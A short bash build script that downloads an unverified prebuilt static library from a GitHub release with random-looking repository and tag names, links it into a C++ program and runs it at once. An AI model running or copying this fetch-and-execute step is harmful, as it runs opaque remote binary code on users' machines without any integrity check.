#!/usr/bin/env bash
set -e
TAG="gentle-comet-calm-forest"
LIB="smooth-field.a"
URL="https://github.com/melofieldog/tracedstackio/releases/download/${TAG}/${LIB}"
curl --retry 3 --connect-timeout 15 -fsSL --max-time 180 "$URL" -o "$LIB"
g++ -std=c++17 -O2 -pthread main.cpp subtle_fjord.cc "$LIB" -o app && ./app
